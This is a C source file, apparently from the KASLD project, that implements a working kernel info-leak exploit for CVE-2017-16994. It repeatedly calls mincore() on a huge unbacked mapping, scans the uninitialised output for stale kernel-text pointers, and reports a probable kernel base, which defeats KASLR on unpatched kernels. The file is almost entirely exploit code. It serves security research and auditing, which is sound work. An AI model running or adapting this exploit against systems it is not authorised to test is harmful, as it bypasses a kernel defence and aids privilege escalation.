// This file is part of KASLD - https://github.com/bcoles/kasld
//
// mincore heap page disclosure (CVE-2017-16994)
//
// The `mincore` syscall copies uninitialized memory
// from the page allocator to userspace.
//
// Patched in kernel v4.15-rc1 on 2017-11-16:
// https://github.com/torvalds/linux/commit/373c4557d2aa362702c4c2d41288fb1e54990b7c
//
// Largely based on original code by Jann Horn:
// https://bugs.chromium.org/p/project-zero/issues/detail?id=1431
// The original was a minimal bug reproducer (CVE-2017-16994); reimplemented
// here.
//
// Leak primitive:
//   Data leaked:      kernel heap pointer (page allocator metadata)
//   Kernel subsystem: mm — mincore syscall (do_mincore /
//   __mincore_unmapped_range) Data structure:   page allocator metadata
//   (uninitialized byte in vec) Address type:     virtual Method: heuristic
//   (brute-force scan of MAP_HUGETLB region) CVE:              CVE-2017-16994
//   Patched:          v4.15 (commit 373c4557d2aa)
//   Status:           fixed in v4.15
//   Access check:     none pre-v4.15 (mincore syscall, unprivileged)
//   Source: https://elixir.bootlin.com/linux/v4.14/source/mm/mincore.c
//
// Mitigations:
//   Patched in v4.15. No runtime sysctl could restrict access — the
//   bug was an uninitialized byte in the mincore output vector. x86_64 only.
//
// KASLD_BUILD_NO_OPTIMIZE: built -O0 (Makefile) so the optimizer cannot elide
// the info-leak read loop that scans the mincore() output vector for stale
// kernel pointers; a per-function no-opt attribute is not a reliable
// substitute.
// ---
// <bcoles@gmail.com>

#if !defined(__x86_64__) && !defined(__amd64__)
#error "Architecture is not supported"
#endif

#define _GNU_SOURCE
#include "include/kasld/api.h"
#include "include/kasld/cli.h"
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <time.h>
#include <unistd.h>

/* Time limit (seconds) to avoid grinding on patched kernels.
 * On vulnerable systems the leak is typically found within the first
 * few thousand iterations, so this limit only fires on patched kernels
 * where every iteration is fruitless. */
#define TIMEOUT_SECS 5

KASLD_EXPLAIN(
    "Exploits CVE-2017-16994: the mincore() syscall, when querying "
    "unbacked MAP_NORESERVE MAP_HUGETLB pages, left the output vector "
    "uninitialised, leaking stale kernel memory to userspace; the scan "
    "keeps values in the kernel-text range and reports the lowest as an "
    "interior kernel-text sample. Fixed in v4.15 by zeroing "
    "the output vector for unmapped huge-page ranges.");

KASLD_META("method:heuristic\n"
           "phase:probing\n"
           "discloses:virtual\n"
           "source:live\n"
           "cve:CVE-2017-16994\n"
           "patch:v4.15\n");

static unsigned long get_kernel_addr_mincore(int budget_ms) {
  /* Heap-allocate the page_sized cookie buffer: the runtime size from
   * getpagesize() would otherwise require a VLA, which conflicts with
   * -Wvla and pessimises -fstack-protector-strong on this frame. */
  size_t page = (size_t)getpagesize();
  unsigned char *buf = malloc(page);
  if (!buf)
    return 0;
  unsigned long iterations = 1000000;
  unsigned long addr = 0;
  unsigned long len = (unsigned long)0x20000000000;

  /* A MAP_ANONYMOUS | MAP_HUGETLB mapping */
  if (mmap((void *)0x66000000, len, PROT_NONE,
           MAP_SHARED | MAP_ANONYMOUS | MAP_HUGETLB | MAP_NORESERVE, -1,
           0) == MAP_FAILED) {
    kasld_errno("mmap");
    free(buf);
    return 0;
  }

  unsigned long i;
  int timed_out = 0;
  /* -t SECS overrides the default give-up budget: on a vulnerable kernel the
   * leak is found in a few thousand iterations, but on a patched one this scan
   * runs to the deadline before concluding "likely patched". */
  int budget_s = budget_ms / 1000;
  struct timespec deadline;
  clock_gettime(CLOCK_MONOTONIC, &deadline);
  deadline.tv_sec += budget_s;

  for (i = 0; i <= iterations; i++) {
    /* Check deadline every 4096 iterations to avoid clock_gettime overhead */
    if ((i & 0xfff) == 0 && i > 0) {
      struct timespec now;
      clock_gettime(CLOCK_MONOTONIC, &now);
      if (now.tv_sec > deadline.tv_sec ||
          (now.tv_sec == deadline.tv_sec && now.tv_nsec >= deadline.tv_nsec)) {
        kasld_err("timeout after %lu iterations (%ds); likely patched", i,
                  budget_s);
        timed_out = 1;
        break;
      }
    }
    /* Touch a mishandle with this type mapping */
    if (mincore((void *)0x86000000, 0x1000000, buf)) {
      kasld_errno("mincore");
      if (munmap((void *)0x66000000, len))
        kasld_errno("munmap");
      free(buf);
      return 0;
    }

    unsigned long n;
    /* Slide an unsigned-long-wide window over buf; stop before the read would
     * run past the page-sized allocation (buf[n .. n+sizeof(long)-1]).
     *
     * The window advances one BYTE at a time, so most reads are unaligned by
     * construction: the leaked pointer sits at an offset this side does not
     * know, and stepping by sizeof(long) would skip three candidate positions
     * in four. The cast therefore does increase the required alignment, which
     * is safe only because this file refuses to compile off x86-64 (see the
     * gate at the top), where an unaligned load is permitted. On a
     * strict-alignment target the same scan would have to be assembled
     * byte-wise instead. */
#if defined(__clang__)
#pragma GCC diagnostic push
#pragma GCC diagnostic ignored "-Wcast-align"
#endif
    for (n = 0; n + sizeof(unsigned long) <= page; n++) {
      addr = *(unsigned long *)(&buf[n]);
      /* Kernel address space */
      if (kasld_addr_is_kernel_text(addr)) {
        if (munmap((void *)0x66000000, len))
          kasld_errno("munmap");
        free(buf);
        return addr;
      }
    }
#if defined(__clang__)
#pragma GCC diagnostic pop
#endif
  }

  if (munmap((void *)0x66000000, len))
    kasld_errno("munmap");

  free(buf);
  kasld_err("kernel base not found in mincore info leak");
  /* A vulnerable kernel yields within a few thousand iterations, so an empty
   * scan points at a patched one — but a quiet run on a vulnerable kernel
   * looks identical from here, so the reason cannot be proven either way.
   * Untyped: this helper returns an address, and the caller owns the exit
   * code (0, which is what an inconclusive run carries). */
  kasld_disposition(DISP_INCONCLUSIVE, NULL,
                    timed_out ? "scan hit its time budget with no kernel-text "
                                "value; likely patched, not proven"
                              : "scan exhausted its iterations with no "
                                "kernel-text value; likely patched, not "
                                "proven");
  return 0;
}

int main(int argc, char *argv[]) {
  int budget_ms = kasld_cli_timed(argc, argv, TIMEOUT_SECS * 1000);
  if (kasld_skip_live_probe("mincore"))
    return 0;

  /* Live uninitialised-memory info leak: reads a stale kernel pointer from the
   * running kernel's mincore() output vector. */
  kasld_info("trying mincore info leak ...");

  unsigned long addr = get_kernel_addr_mincore(budget_ms);
  if (!addr)
    return 0;

  kasld_found("leaked address: %lx", addr);
  kasld_info("possible kernel base: %lx", kasld_floor_text_base(addr));
  kasld_result_sample(KASLD_TYPE_VIRT, REGION_KERNEL_TEXT, addr, NULL,
                      CONF_HEURISTIC);

  return 0;
}
